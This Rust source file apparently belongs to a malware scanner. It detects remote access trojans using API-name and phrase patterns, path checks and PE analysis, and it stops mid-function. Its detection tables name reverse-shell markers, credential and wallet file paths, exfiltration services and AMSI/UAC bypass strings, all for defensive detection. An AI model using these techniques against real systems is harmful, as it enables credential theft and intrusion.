//! RAT-focused heuristics.
//!
//! Three independent sources of evidence are combined:
//!
//! 1. **Capability patterns** — API names, .NET type names and characteristic
//!    phrases, matched in one pass with an Aho-Corasick automaton over the
//!    raw bytes (ASCII and UTF-16LE, case-insensitive).
//! 2. **Structure** — anomalies of the PE/ELF/Mach-O/.NET container and of
//!    the file's location and name.
//! 3. **Script semantics** — language-aware rules for PowerShell, VBScript,
//!    batch, shell, Python and friends.
//!
//! Findings from different categories add up, while several findings of one
//! category have diminishing returns (see [`crate::scan::models::compute_score`]).

use crate::core::pattern::AhoCorasick;
use crate::core::{entropy, platform};
use crate::core::{ip as cip, strings as cstrings};
use crate::scan::dotnet::DotNetInfo;
use crate::scan::elf::ElfFile;
use crate::scan::filetype::Lang;
use crate::scan::macho::MachoFile;
use crate::scan::models::{Category, FileKind, Finding, Ioc, IocKind};
use crate::scan::pe::PeFile;
use std::collections::HashSet;
use std::path::Path;
use std::sync::OnceLock;

// ---------------------------------------------------------------------------
// Capability table
// ---------------------------------------------------------------------------

struct Cap {
    id: &'static str,
    title: &'static str,
    category: Category,
    score: u32,
    /// API or type names; matched as whole words.
    tokens: &'static [&'static str],
    /// Characteristic phrases; matched as substrings.
    phrases: &'static [&'static str],
    need_tokens: usize,
    need_phrases: usize,
    /// Alternatively: at least `n` tokens *and* `m` phrases.
    need_both: Option<(usize, usize)>,
    mitre: &'static [&'static str],
    desc: &'static str,
}

const fn cap(
    id: &'static str,
    title: &'static str,
    category: Category,
    score: u32,
    tokens: &'static [&'static str],
    phrases: &'static [&'static str],
    need_tokens: usize,
    need_phrases: usize,
    mitre: &'static [&'static str],
    desc: &'static str,
) -> Cap {
    Cap { id, title, category, score, tokens, phrases, need_tokens, need_phrases, need_both: None, mitre, desc }
}

const fn cap_both(
    id: &'static str,
    title: &'static str,
    category: Category,
    score: u32,
    tokens: &'static [&'static str],
    phrases: &'static [&'static str],
    need_tokens: usize,
    need_phrases: usize,
    mitre: &'static [&'static str],
    desc: &'static str,
) -> Cap {
    Cap { id, title, category, score, tokens, phrases, need_tokens, need_phrases, need_both: Some((need_tokens, need_phrases)), mitre, desc }
}

const CAPS: &[Cap] = &[
    // ---- injection ---------------------------------------------------------
    cap(
        "INJECT.REMOTE_THREAD",
        "Remote thread injection",
        Category::Injection,
        60,
        &[
            "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "NtMapViewOfSection", "QueueUserAPC",
            "NtQueueApcThread", "RtlCreateUserThread", "NtCreateThreadEx", "OpenProcess", "SetThreadContext",
            "GetThreadContext", "NtUnmapViewOfSection", "ZwMapViewOfSection", "VirtualProtectEx", "NtWriteVirtualMemory",
        ],
        &["CreateRemoteThread", "remote thread injection"],
        3,
        1,
        &["T1055"],
        "The binary can allocate memory in another process, write code into it and start a thread there, the classic way RATs hide inside legitimate processes.",
    ),
    cap(
        "INJECT.HOLLOWING",
        "Process hollowing",
        Category::Injection,
        65,
        &["NtUnmapViewOfSection", "ZwUnmapViewOfSection", "SetThreadContext", "GetThreadContext", "ResumeThread", "CreateProcessA", "CreateProcessW"],
        &["CREATE_SUSPENDED", "process hollowing", "NtUnmapViewOfSection"],
        3,
        1,
        &["T1055.012"],
        "The binary can start a suspended process, replace its image and resume it, so that malicious code runs under the identity of a trusted process.",
    ),
    cap(
        "INJECT.APC",
        "APC queue injection",
        Category::Injection,
        50,
        &["QueueUserAPC", "NtQueueApcThread", "NtTestAlert", "KeInitializeApc"],
        &["QueueUserAPC"],
        2,
        1,
        &["T1055.004"],
        "The binary queues asynchronous procedure calls into another thread, an alternative to creating a remote thread.",
    ),
    // ---- surveillance ------------------------------------------------------
    cap_both(
        "KEYLOG.HOOK",
        "Keyboard capture",
        Category::Keylogging,
        55,
        &[
            "SetWindowsHookExA", "SetWindowsHookExW", "SetWindowsHookEx", "GetAsyncKeyState", "GetKeyboardState",
            "RegisterRawInputDevices", "GetForegroundWindow", "GetWindowTextA", "GetWindowTextW", "CallNextHookEx",
            "GetKeyState", "LowLevelKeyboardProc", "WH_KEYBOARD_LL",
        ],
        &["keylogger", "keystrokes", "keyboard hook", "GetAsyncKeyState"],
        2,
        1,
        &["T1056.001"],
        "The binary can capture keystrokes, a core feature of almost every remote access trojan.",
    ),
    cap(
        "SCREEN.CAPTURE",
        "Screen capture",
        Category::ScreenCapture,
        45,
        &[
            "BitBlt", "GetDesktopWindow", "CreateCompatibleDC", "CreateCompatibleBitmap", "PrintWindow", "GetSystemMetrics",
            "StretchBlt", "GetWindowDC", "GetDC", "CopyFromScreen", "CopyPixelOperation", "GetBounds",
        ],
        &["screen capture", "screenshot", "CopyFromScreen"],
        3,
        1,
        &["T1113"],
        "The binary can capture the contents of the screen.",
    ),
    cap_both(
        "AV.CAPTURE",
        "Microphone or camera capture",
        Category::AudioVideo,
        50,
        &[
            "waveInOpen", "waveInStart", "waveInAddBuffer", "mciSendStringA", "mciSendStringW", "mciSendString",
            "capCreateCaptureWindowA", "capCreateCaptureWindowW", "DirectSoundCreate", "AudioClient", "WaveInEvent",
        ],
        &["avicap32", "webcam", "microphone", "audio capture", "video capture", "NAudio", "waveInOpen", "capCreateCaptureWindow", "mciSendString"],
        2,
        1,
        &["T1125", "T1123"],
        "The binary can record audio or video from the victim's microphone or camera.",
    ),
    cap(
        "RAT.CLIPBOARD",
        "Clipboard monitoring",
        Category::Privacy,
        30,
        &["OpenClipboard", "GetClipboardData", "SetClipboardData", "AddClipboardFormatListener", "GetClipboardSequenceNumber"],
        &["clipboard"],
        2,
        0,
        &["T1115"],
        "The binary can read or modify the clipboard, used to steal copied passwords and replace crypto addresses.",
    ),
    // ---- credentials -------------------------------------------------------
    cap(
        "CRED.TOKEN",
        "Credential and token access",
        Category::CredentialAccess,
        50,
        &[
            "CredEnumerateA", "CredEnumerateW", "LsaEnumerateLogonSessions", "CryptUnprotectData", "LsaRetrievePrivateData",
            "DuplicateTokenEx", "ImpersonateLoggedOnUser", "LogonUserA", "LogonUserW", "SamQueryInformationUser",
            "LsaOpenPolicy", "OpenProcessToken", "AdjustTokenPrivileges", "LsaLogonUser",
        ],
        &["SeDebugPrivilege", "SeImpersonatePrivilege", "lsass.exe", "\\SAM\\", "DPAPI"],
        2,
        1,
        &["T1003", "T1134"],
        "The binary can read stored credentials or impersonate other users, which lets a RAT move laterally without knowing passwords.",
    ),
    cap(
        "CRED.BROWSER",
        "Browser credential theft",
        Category::CredentialAccess,
        55,
        &["Login Data", "Web Data", "cookies.sqlite", "logins.json", "key3.db", "key4.db", "Local State"],
        &[
            "\\Google\\Chrome\\User Data",
            "\\Mozilla\\Firefox\\Profiles",
            "\\Microsoft\\Edge\\User Data",
            "\\BraveSoftware\\Brave-Browser",
            "\\Opera Software\\Opera Stable",
            "Login Data",
            "cookies.sqlite",
        ],
        0,
        2,
        &["T1555.003"],
        "The binary accesses browser profile databases, where saved passwords, cookies and autofill data are stored.",
    ),
    cap(
        "CRED.MESSENGER",
        "Messenger and wallet theft",
        Category::CredentialAccess,
        45,
        &[],
        &[
            "\\discord\\Local Storage\\leveldb",
            "\\Telegram Desktop\\tdata",
            "\\Signal\\sql",
            "wallet.dat",
            "\\Electrum\\wallets",
            "\\MetaMask",
            "Steam\\config\\loginusers.vdf",
        ],
        0,
        1,
        &["T1555", "T1530"],
        "The binary targets messaging applications or cryptocurrency wallets, a common stealer/RAT add-on.",
    ),
    cap_both(
        "CRED.SSH",
        "SSH key theft",
        Category::CredentialAccess,
        40,
        // The OpenSSH tools list every key type, so the key paths only count
        // together with a way of getting the data out.
        &[
            ".ssh/id_rsa", ".ssh/id_dsa", ".ssh/id_ecdsa", ".ssh/id_ed25519", ".ssh/identity",
            ".ssh\\id_rsa", ".ssh\\id_dsa", ".ssh\\id_ecdsa", ".ssh\\id_ed25519", ".ssh\\identity",
        ],
        &[
            "api.telegram.org", "discord.com/api/webhooks", "webhook", "smtp", "ftp://", "zipfile", "send_file",
            "pastebin", "anonfiles", "transfer.sh",
        ],
        2,
        1,
        &["T1552.004"],
        "The binary looks for SSH private keys and has a way to send them elsewhere, which gives access to other machines.",
    ),
    // ---- persistence -------------------------------------------------------
    cap_both(
        "PERSIST.REGISTRY",
        "Registry autostart",
        Category::Persistence,
        45,
        &["RegSetValueExA", "RegSetValueExW", "RegSetValueEx", "RegCreateKeyExA", "RegCreateKeyExW", "RegOpenKeyExA", "RegOpenKeyExW"],
        &[
            "\\CurrentVersion\\Run",
            "\\CurrentVersion\\RunOnce",
            "\\Policies\\Explorer\\Run",
            "\\CurrentVersion\\Policies\\System",
            "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        ],
        1,
        1,
        &["T1547.001"],
        "The binary writes to the Windows Run keys so that it starts with every logon.",
    ),
    cap(
        "PERSIST.TASK",
        "Scheduled task or service creation",
        Category::Persistence,
        40,
        &["CreateServiceA", "CreateServiceW", "OpenSCManagerA", "OpenSCManagerW", "ChangeServiceConfigA", "ChangeServiceConfigW", "StartServiceA", "StartServiceW"],
        &[
            "schtasks /create",
            "Register-ScheduledTask",
            "New-ScheduledTask",
            "sc create",
            "New-Service",
            "Register-ScheduledJob",
            "WMIEventConsumer",
        ],
        2,
        1,
        &["T1053.005", "T1543.003"],
        "The binary can register a scheduled task or a service to survive reboots.",
    ),
    cap(
        "PERSIST.STARTUP",
        "Startup folder persistence",
        Category::Persistence,
        30,
        &[],
        &[
            "\\Start Menu\\Programs\\Startup",
            "\\Start Menu\\Programs\\StartUp",
            "shell:startup",
            "shell:common startup",
            "autorun.inf",
        ],
        0,
        1,
        &["T1547.001"],
        "The binary drops itself into an autostart location.",
    ),
    cap_both(
        "PERSIST.USB",
        "Removable drive spreading",
        Category::Persistence,
        40,
        &["GetDriveTypeA", "GetDriveTypeW", "GetDriveType", "GetLogicalDrives", "GetLogicalDriveStringsA", "GetLogicalDriveStringsW"],
        &["autorun.inf", "removable", "USB spread", "DriveTypeRemovable"],
        2,
        1,
        &["T1091"],
        "The binary enumerates drives and can copy itself to removable media, as njRAT and several worms do.",
    ),
    // ---- evasion -----------------------------------------------------------
    cap_both(
        "EVADE.ANTIDEBUG",
        "Anti-debugging and anti-VM checks",
        Category::Evasion,
        40,
        &[
            "IsDebuggerPresent", "CheckRemoteDebuggerPresent", "NtQueryInformationProcess", "NtSetInformationThread",
            "OutputDebugStringA", "BlockInput", "NtQuerySystemInformation", "GetTickCount", "QueryPerformanceCounter",
            "EnumServicesStatusA", "EnumServicesStatusW",
        ],
        &[
            "VMware",
            "VirtualBox",
            "VBoxService",
            "QEMU",
            "SbieDll",
            "Sandboxie",
            "wireshark",
            "procmon",
            "ollydbg",
            "x64dbg",
            "HARDWARE\\Description\\System",
            "SystemBiosVersion",
            "vboxguest",
        ],
        2,
        2,
        &["T1622", "T1497"],
        "The binary checks whether it is being debugged or run inside a virtual machine or sandbox, and can terminate itself when it is.",
    ),
    cap(
        "EVADE.AMSI_ETW",
        "AMSI or ETW tampering",
        Category::Evasion,
        60,
        &["AmsiScanBuffer", "AmsiInitialize", "AmsiUninitialize", "EtwEventWrite", "NtTraceEvent", "AmsiOpenSession"],
        &["amsiInitFailed", "AmsiScanBuffer", "EtwEventWrite", "amsiContext", "AmsiUtils"],
        1,
        1,
        &["T1562.001"],
        "The binary patches or disables the Antimalware Scan Interface or Event Tracing for Windows so that scripts and .NET payloads run unscanned.",
    ),
    cap(
        "EVADE.UAC",
        "UAC bypass",
        Category::Evasion,
        50,
        &["DelegateExecute", "IFileOperation", "ICMLuaUtil", "CoGetObject"],
        &["fodhelper", "eventvwr", "sdclt", "computerdefaults", "cmstp", "CompMgmtLauncher", "bypassuac"],
        0,
        2,
        &["T1548.002"],
        "The binary references an auto-elevating Windows component and the DelegateExecute verb, the standard recipe for a UAC bypass.",
    ),
    cap(
        "EVADE.HIDE",
        "Hidden window or process hiding",
        Category::Evasion,
        25,
        &["ShowWindow", "SW_HIDE", "SetWindowDisplayAffinity", "NtSetInformationProcess"],
        &["-w hidden", "-windowstyle hidden", "SW_HIDE", "hidewindow", "hide process"],
        2,
        1,
        &["T1564.003"],
        "The binary hides its windows or process so the operator is not noticed.",
    ),
    // ---- remote control ----------------------------------------------------
    cap_both(
        "RAT.SHELL",
        "Remote command execution",
        Category::RatCapability,
        45,
        &[
            "CreateProcessA", "CreateProcessW", "ShellExecuteA", "ShellExecuteW", "ShellExecuteExA", "ShellExecuteExW",
            "WinExec", "CreatePipe", "PeekNamedPipe", "ReadFile", "WriteFile", "system", "execve", "execl", "popen",
            "posix_spawn", "execvp", "fork",
        ],
        &[
            "cmd.exe /c",
            "cmd /c",
            "powershell -nop",
            "/bin/sh -c",
            "whoami",
            "systeminfo",
            "ipconfig /all",
            "tasklist",
            "netstat -an",
            "net user",
            "nltest",
        ],
        3,
        1,
        &["T1059"],
        "The binary can start programs and run system commands, the primary function of a remote access trojan.",
    ),
    cap_both(
        "RAT.PLUGIN",
        "Plugin loading",
        Category::RatCapability,
        20,
        &["LoadLibraryA", "LoadLibraryW", "LoadLibraryExA", "LoadLibraryExW", "GetProcAddress", "Assembly.Load", "Assembly.LoadFrom", "Assembly.LoadFile", "dlopen", "dlsym"],
        &[
            "plugin.dll", "plugin.so", "plugins\\", "plugins/", "LoadPlugin", "PluginCommand", "Assembly.Load",
            "Assembly.LoadFrom", "Assembly.LoadFile",
        ],
        2,
        1,
        &["T1129"],
        "The binary loads external modules at run time, which lets the operator extend it with new capabilities.",
    ),
    cap(
        "RAT.WMI",
        "WMI automation",
        Category::RatCapability,
        40,
        &["ManagementObjectSearcher", "ManagementObject", "IWbemLocator", "IWbemServices", "ExecQuery", "Win32_Process", "Win32_OperatingSystem"],
        &["winmgmts:", "root\\cimv2", "Win32_Process", "Win32_OperatingSystem", "InvokeMethod", "SELECT * FROM"],
        2,
        2,
        &["T1047"],
        "The binary uses WMI to enumerate the system or execute commands, a favourite technique of RAT operators.",
    ),
    cap(
        "RAT.DOWNLOAD",
        "Download and execute",
        Category::RatCapability,
        40,
        &["URLDownloadToFileA", "URLDownloadToFileW", "URLDownloadToCacheFileA", "InternetReadFile", "WinHttpReadData", "HttpSendRequestA", "HttpSendRequestW"],
        &["DownloadAndExecute", "DownloadFile", "DownloadString", "urlcache", "DownloadPayload"],
        2,
        1,
        &["T1105"],
        "The binary can fetch a remote file and run it, used to pull second-stage payloads and updates.",
    ),
    cap_both(
        "RAT.FILEMANAGER",
        "Remote file management",
        Category::RatCapability,
        25,
        &[
            "FindFirstFileA", "FindFirstFileW", "FindNextFileA", "FindNextFileW", "GetFileAttributesA", "GetFileAttributesW",
            "CopyFileA", "CopyFileW", "MoveFileA", "MoveFileW", "DeleteFileA", "DeleteFileW", "SetFileAttributesA",
            "GetFileSize", "SHFileOperationA", "SHFileOperationW",
        ],
        &["FileManager", "RemoteDesktop", "FileTransfer", "UploadFile", "DownloadFile"],
        4,
        1,
        &["T1083", "T1105"],
        "The binary can browse, upload, download and delete files, the file manager component of a RAT.",
    ),
    cap(
        "RAT.PASSWORD_RECOVERY",
        "Password recovery module",
        Category::CredentialAccess,
        45,
        &[],
        &["PasswordRecovery", "GetPasswordRecovery", "MailRecovery", "BrowserRecovery", "FTPRecovery", "Pidgin", "FileZilla", "WinSCP", "OutlookRecovery"],
        0,
        2,
        &["T1555"],
        "The binary contains a password recovery module for browsers, mail clients or FTP tools.",
    ),
    cap_both(
        "RAT.C2_ENCRYPT",
        "Encrypted C2 channel",
        Category::Network,
        30,
        &["Aes256", "Aes128", "RijndaelManaged", "Rfc2898DeriveBytes", "PBKDF2", "AesCryptoServiceProvider", "RSACryptoServiceProvider", "RSACryptoServiceProvider.Encrypt"],
        &["ServerSignature", "EncryptedPacket", "EncryptPacket", "DecryptPacket"],
        2,
        1,
        &["T1573"],
        "The binary encrypts its network traffic, as modern RATs do to hide their command channel.",
    ),
    // ---- network -----------------------------------------------------------
    cap_both(
        "NET.CLIENT",
        "Network client",
        Category::Network,
        25,
        &[
            "WSAStartup", "socket", "connect", "send", "recv", "InternetOpenA", "InternetOpenW", "InternetConnectA",
            "InternetConnectW", "HttpOpenRequestA", "HttpOpenRequestW", "WinHttpOpen", "WinHttpConnect", "DnsQuery_A",
            "getaddrinfo", "gethostbyname", "TcpClient", "WebClient", "HttpClient", "SslStream",
        ],
        &["http://", "https://", "ws://", "wss://", "User-Agent"],
        5,
        1,
        &["T1071"],
        "The binary opens network connections. On its own this is normal; combined with the other capabilities it indicates a command-and-control channel.",
    ),
    cap_both(
        "NET.PROXY",
        "SOCKS or port forwarding",
        Category::Network,
        40,
        &["SOCKS5", "SOCKS4", "HttpTunnel", "PortForward", "CreateIoCompletionPort"],
        &["SOCKS5", "socks5://", "port forwarding", "reverse proxy", "SOCKS server"],
        2,
        2,
        &["T1090"],
        "The binary can act as a SOCKS proxy or port forwarder, which turns the victim into a pivot into its network.",
    ),
    cap(
        "NET.MINER",
        "Cryptocurrency miner",
        Category::Other,
        60,
        &["xmrig", "stratum+tcp", "cryptonight", "randomx", "nicehash"],
        &["stratum+tcp", "xmrig", "cryptonight", "nicehash", "minerd", "cpuminer"],
        1,
        1,
        &["T1496"],
        "The binary contains a cryptocurrency miner, a common payload alongside RATs.",
    ),
    // ---- platform specific -------------------------------------------------
    cap_both(
        "ELF.REVERSE_SHELL",
        "Linux reverse shell",
        Category::RatCapability,
        50,
        &["socket", "connect", "fork", "dup2", "execve", "execl", "execvp", "system", "popen"],
        &["/bin/sh", "/bin/bash", "/dev/tcp/"],
        4,
        1,
        &["T1059.004"],
        "The binary combines socket and process primitives in the pattern of a reverse shell or a Linux backdoor.",
    ),
    cap_both(
        "ELF.ROOTKIT",
        "Linux persistence or rootkit markers",
        Category::Persistence,
        45,
        &["ptrace", "prctl", "dlopen", "dlsym", "mmap", "mprotect"],
        &["/etc/ld.so.preload", "LD_PRELOAD", "/proc/self/maps", "/dev/shm", "systemctl enable", "/etc/crontab", "/etc/rc.local", ".bashrc"],
        3,
        3,
        &["T1574.006", "T1053"],
        "The binary references preload, shared-memory or init locations used by Linux backdoors and rootkits.",
    ),
];

struct Pat {
    cap: u32,
    is_token: bool,
    len: usize,
    wide: bool,
    text: &'static str,
}

struct CapDb {
    ac: AhoCorasick,
    pats: Vec<Pat>,
}

fn cap_db() -> &'static CapDb {
    static DB: OnceLock<CapDb> = OnceLock::new();
    DB.get_or_init(|| {
        let mut patterns: Vec<Vec<u8>> = Vec::new();
        let mut pats: Vec<Pat> = Vec::new();
        for (ci, c) in CAPS.iter().enumerate() {
            for (is_token, list) in [(true, c.tokens), (false, c.phrases)] {
                for &p in list {
                    if p.is_empty() {
                        continue;
                    }
                    let lower: Vec<u8> = p.bytes().map(|b| b.to_ascii_lowercase()).collect();
                    for wide in [false, true] {
                        let bytes = if wide { crate::scan::signatures::RuleString::utf16(&lower) } else { lower.clone() };
                        patterns.push(bytes);
                        pats.push(Pat { cap: ci as u32, is_token, len: p.len(), wide, text: p });
                    }
                }
            }
        }
        CapDb { ac: AhoCorasick::new(patterns), pats }
    })
}

fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn is_word_u16(u: u16) -> bool {
    if u >= 128 {
        true
    } else {
        is_word_byte(u as u8)
    }
}

/// Whole-word check around a match that ends at `end`.
fn boundary_ok(data: &[u8], end: usize, len: usize, wide: bool) -> bool {
    if wide {
        // A wide pattern occupies `2 * len` bytes.
        let start = end - 2 * len;
        let prev = start >= 2 && is_word_u16(u16::from_le_bytes([data[start - 2], data[start - 1]]));
        let next = end + 1 < data.len() && is_word_u16(u16::from_le_bytes([data[end], data[end + 1]]));
        !prev && !next
    } else {
        let start = end - len;
        let prev = start > 0 && is_word_byte(data[start - 1]);
        let next = end < data.len() && is_word_byte(data[end]);
        !prev && !next
    }
}

struct CapHits {
    tokens: Vec<HashSet<u32>>,
    phrases: Vec<HashSet<u32>>,
    offset: Vec<std::collections::HashMap<u32, usize>>,
}

fn scan_caps(data: &[u8]) -> CapHits {
    let db = cap_db();
    let n = CAPS.len();
    let mut hits = CapHits {
        tokens: vec![HashSet::new(); n],
        phrases: vec![HashSet::new(); n],
        offset: vec![std::collections::HashMap::new(); n],
    };
    let sample = &data[..data.len().min(96 << 20)];
    db.ac.find_all_fold(sample, |p, end| {
        let pat = &db.pats[p];
        if pat.is_token && !boundary_ok(sample, end, pat.len, pat.wide) {
            return;
        }
        let c = pat.cap as usize;
        if pat.is_token {
            hits.tokens[c].insert(p as u32);
        } else {
            hits.phrases[c].insert(p as u32);
        }
        hits.offset[c].entry(p as u32).or_insert(end);
    });
    hits
}

fn capability_findings(hits: &CapHits, trusted: bool) -> Vec<Finding> {
    if trusted {
        // API names and phrases such as "whoami" or "http://" describe what
        // every system utility does. In a system directory only signatures,
        // extracted configurations and structural anomalies count.
        return Vec::new();
    }
    let db = cap_db();
    let mut out = Vec::new();
    for (ci, c) in CAPS.iter().enumerate() {
        let nt = hits.tokens[ci].len();
        let np = hits.phrases[ci].len();
        let triggered = match c.need_both {
            Some((t, p)) => nt >= t && np >= p,
            None => (c.need_tokens > 0 && nt >= c.need_tokens) || (c.need_phrases > 0 && np >= c.need_phrases),
        };
        if !triggered {
            continue;
        }
        let mut f = Finding::new(c.id, c.title, c.score, c.category).desc(c.desc).mitre(c.mitre);
        let mut evidence: Vec<(usize, String)> = Vec::new();
        for &p in hits.tokens[ci].iter().chain(hits.phrases[ci].iter()) {
            let off = hits.offset[ci].get(&p).copied().unwrap_or(0);
            let pat = &db.pats[p as usize];
            let kind = if pat.is_token { "api" } else { "text" };
            evidence.push((off, format!("{} '{}' at 0x{:x}", kind, pat.text, off)));
        }
        evidence.sort();
        for (_, e) in evidence.into_iter().take(8) {
            f = f.evidence(e);
        }
        f.evidence.push(format!("{} API name(s), {} phrase(s) matched", nt, np));
        out.push(f);
    }
    out
}

// ---------------------------------------------------------------------------
// Public interface
// ---------------------------------------------------------------------------

/// Everything the heuristics need to know about a file.
pub struct HeuristicInput<'a> {
    pub data: &'a [u8],
    pub path: &'a Path,
    pub kind: FileKind,
    pub script: Option<Lang>,
    pub pe: Option<&'a PeFile>,
    pub elf: Option<&'a ElfFile>,
    pub macho: Option<&'a MachoFile>,
    pub dotnet: Option<&'a DotNetInfo>,
}

/// Findings, indicators and a sample of interesting strings.
#[derive(Debug, Default)]
pub struct HeuristicOutput {
    pub findings: Vec<Finding>,
    pub iocs: Vec<Ioc>,
    pub strings: Vec<String>,
}

/// Run every heuristic analyser.
pub fn analyze(input: &HeuristicInput) -> HeuristicOutput {
    let mut out = HeuristicOutput::default();
    let trusted = in_trusted_system_dir(input.path);
    let hits = scan_caps(input.data);
    out.findings.extend(capability_findings(&hits, trusted));
    out.findings.extend(path_findings(input.path, input.kind));
    if let Some(pe) = input.pe {
        out.findings.extend(pe_findings(input.data, input.path, pe, input.dotnet));
    }
    if let Some(elf) = input.elf {
        out.findings.extend(elf_findings(elf));
    }
    if let Some(m) = input.macho {
        out.findings.extend(macho_findings(m));
    }
    if let Some(dn) = input.dotnet {
        out.findings.extend(dotnet_findings(dn));
    }
    if let Some(lang) = input.script {
        out.findings.extend(script_findings(lang, input.data, trusted));
    }
    if matches!(input.kind, FileKind::Lnk | FileKind::Pdf | FileKind::Ole | FileKind::Rtf | FileKind::OfficeOpenXml) {
        out.findings.extend(document_findings(input.kind, input.data));
    }
    if input.kind == FileKind::Data || input.kind == FileKind::Unknown {
        out.findings.extend(blob_findings(input.data));
    }
    out.iocs = extract_iocs(input.data);
    out.strings = interesting_strings(input.data, &out.iocs);
    dedup_findings(&mut out.findings);
    out
}

fn dedup_findings(findings: &mut Vec<Finding>) {
    let mut seen = HashSet::new();
    findings.retain(|f| seen.insert(f.id.clone()));
}

// ---------------------------------------------------------------------------
// Path and name
// ---------------------------------------------------------------------------

fn lower_name(path: &Path) -> String {
    crate::core::fs::file_name(path).to_ascii_lowercase()
}

/// Whether `path` is inside a directory that belongs to the operating system
/// or its package manager. The directory has to be the root of the path: a
/// payload dropped into `~/Downloads/usr/bin/` is not a system file.
pub fn in_trusted_system_dir(path: &Path) -> bool {
    let p = crate::core::fs::path_str(path).to_ascii_lowercase().replace('\\', "/");
    const UNIX: &[&str] = &[
        "/usr/bin/",
        "/usr/sbin/",
        "/usr/lib/",
        "/usr/libexec/",
        "/usr/share/",
        "/bin/",
        "/sbin/",
        "/lib/",
        "/lib64/",
        "/system/library/",
        "/library/apple/",
    ];
    if UNIX.iter().any(|d| p.starts_with(d)) {
        return true;
    }
    // Windows: a drive letter followed by the system directory.
    let b = p.as_bytes();
    if b.len() > 2 && b[1] == b':' && b[2] == b'/' {
        let rest = &p[3..];
        return ["windows/system32/", "windows/syswow64/", "windows/winsxs/", "windows/servicing/", "windows/explorer.exe"]
            .iter()
            .any(|d| rest.starts_with(d));
    }
    false
}

/// Locations where legitimate executables are rare, on every platform.
/// Accepts paths with either separator.
pub fn is_suspicious_location(full: &str) -> bool {
    let p = full.replace('\\', "/");
    [
        "/temp/", "/tmp/", "/appdata/local/temp", "/downloads/", "/users/public", "/public/", "/programdata/",
        "/recycler/", "/$recycle.bin/", "/windows/tasks/", "/appdata/roaming/", "/appdata/local/", "/perflogs/",
        "/windows/temp/", "/var/tmp/", "/dev/shm/", "/run/user/", "/var/www/", "/media/", "/mnt/", "/.cache/",
        "/private/tmp/", "/private/var/folders/", "/library/application support/", "/volumes/", "/users/shared/",
    ]
    .iter()
    .any(|m| p.contains(m))
}

fn path_findings(path: &Path, kind: FileKind) -> Vec<Finding> {
    let mut out = Vec::new();
    let name = lower_name(path);
    let full = crate::core::fs::path_str(path).to_ascii_lowercase();

    // Unicode right-to-left override hides the real extension.
    if crate::core::fs::file_name(path).contains('\u{202e}') {
        out.push(
            Finding::new("PATH.RLO", "Right-to-left override in file name", 70, Category::Masquerading)
                .desc("The file name contains the Unicode right-to-left override character, which makes an executable look like a document.")
                .evidence(crate::core::fs::file_name(path))
                .mitre(&["T1036.002"]),
        );
    }

    // Double extension: document-looking name that is really a program.
    let parts: Vec<&str> = name.split('.').collect();
    if parts.len() >= 3 {
        let last = parts[parts.len() - 1];
        let prev = parts[parts.len() - 2];
        let doc = ["pdf", "doc", "docx", "jpg", "jpeg", "png", "txt", "xls", "xlsx", "ppt", "pptx", "gif", "mp3", "mp4", "rtf", "zip"];
        let exe = ["exe", "scr", "com", "pif", "bat", "cmd", "vbs", "js", "ps1", "hta", "jar", "msi", "lnk", "cpl"];
        if doc.contains(&prev) && exe.contains(&last) {
            out.push(
                Finding::new("PATH.DOUBLE_EXTENSION", "Executable with a document extension", 40, Category::Masquerading)
                    .desc("The file name uses two extensions so that an executable appears to be a document.")
                    .evidence(name.clone())
                    .mitre(&["T1036.007"]),
            );
        }
    }

    let is_pe = kind == FileKind::Pe;
    if is_pe && !in_trusted_system_dir(path) {
        if platform::WINDOWS_SYSTEM_PROCESSES.iter().any(|p| p.eq_ignore_ascii_case(&name)) {
            out.push(
                Finding::new("PATH.SYSTEM_NAME", "Masquerading as a Windows system process", 50, Category::Masquerading)
                    .desc("The file uses the name of a Windows system process but is not located in a system directory. Legitimate copies of this program are part of Windows.")
                    .evidence(format!("{} in {}", name, crate::core::fs::path_str(path)))
                    .mitre(&["T1036.005"]),
            );
        }
        let system_dlls = [
            "kernel32.dll", "user32.dll", "advapi32.dll", "ntdll.dll", "ws2_32.dll", "wininet.dll", "shell32.dll",
            "gdi32.dll", "crypt32.dll", "ole32.dll", "msvcrt.dll", "winhttp.dll", "urlmon.dll", "comctl32.dll",
        ];
        if system_dlls.contains(&name.as_str()) {
            out.push(
                Finding::new("PATH.SYSTEM_DLL", "Masquerading as a Windows system DLL", 50, Category::Masquerading)
                    .desc("The file uses the name of a Windows system library but is not located in a system directory. Loading it can hijack the real library.")
                    .evidence(format!("{} in {}", name, crate::core::fs::path_str(path)))
                    .mitre(&["T1574.001"]),
            );
        }
    }

    if kind.is_binary_executable() || kind == FileKind::Script {
        if is_suspicious_location(&full) {
            out.push(
                Finding::new("PATH.SUSPICIOUS_LOCATION", "Executable in a transient location", 30, Category::Masquerading)
                    .desc("The file is an executable or script stored in a temporary, download or cache directory, where legitimate programs rarely live.")
                    .evidence(crate::core::fs::path_str(path))
                    .mitre(&["T1036"]),
            );
        }
        if crate::core::fs::is_hidden(path) && !in_trusted_system_dir(path) {
            out.push(
                Finding::new("PATH.HIDDEN", "Hidden executable", 20, Category::Masquerading)
                    .desc("The file or one of its parent directories is hidden.")
                    .evidence(crate::core::fs::path_str(path))
                    .mitre(&["T1564.001"]),
            );
        }
    }
    out
}

// ---------------------------------------------------------------------------
// PE structure
// ---------------------------------------------------------------------------

const COMMON_SECTIONS: &[&str] = &[
    ".text", ".rdata", ".data", ".rsrc", ".reloc", ".idata", ".edata", ".pdata", ".tls", ".bss", ".crt", ".debug",
    ".didat", ".xdata", ".gfids", ".00cfg", ".rodata", ".init", ".fini", ".plt", ".got", ".dynamic", ".dynsym",
    ".dynstr", ".interp", ".note", ".eh_frame", ".comment", ".shstrtab", ".symtab", ".strtab", ".upx0", ".upx1",
    ".ndata", ".aspack", ".adata", ".vmp0", ".vmp1", ".themida", ".enigma1", ".mpress1", ".mpress2", ".cormeta",
    ".mres", "code", "data", "bss", "text", "rdata", "rsrc", "reloc", ".gdata", ".sdata", ".sforce3", ".boom",
];

fn pe_findings(data: &[u8], path: &Path, pe: &PeFile, dotnet: Option<&DotNetInfo>) -> Vec<Finding> {
    let mut out = Vec::new();
    let name = lower_name(path);
    let is_system_name = platform::WINDOWS_SYSTEM_PROCESSES.iter().any(|p| p.eq_ignore_ascii_case(&name));

    // Compile timestamp.
    let ts = pe.timestamp;
    let now = crate::core::time::now_unix();
    if ts == 0 || ts < 631_152_000 {
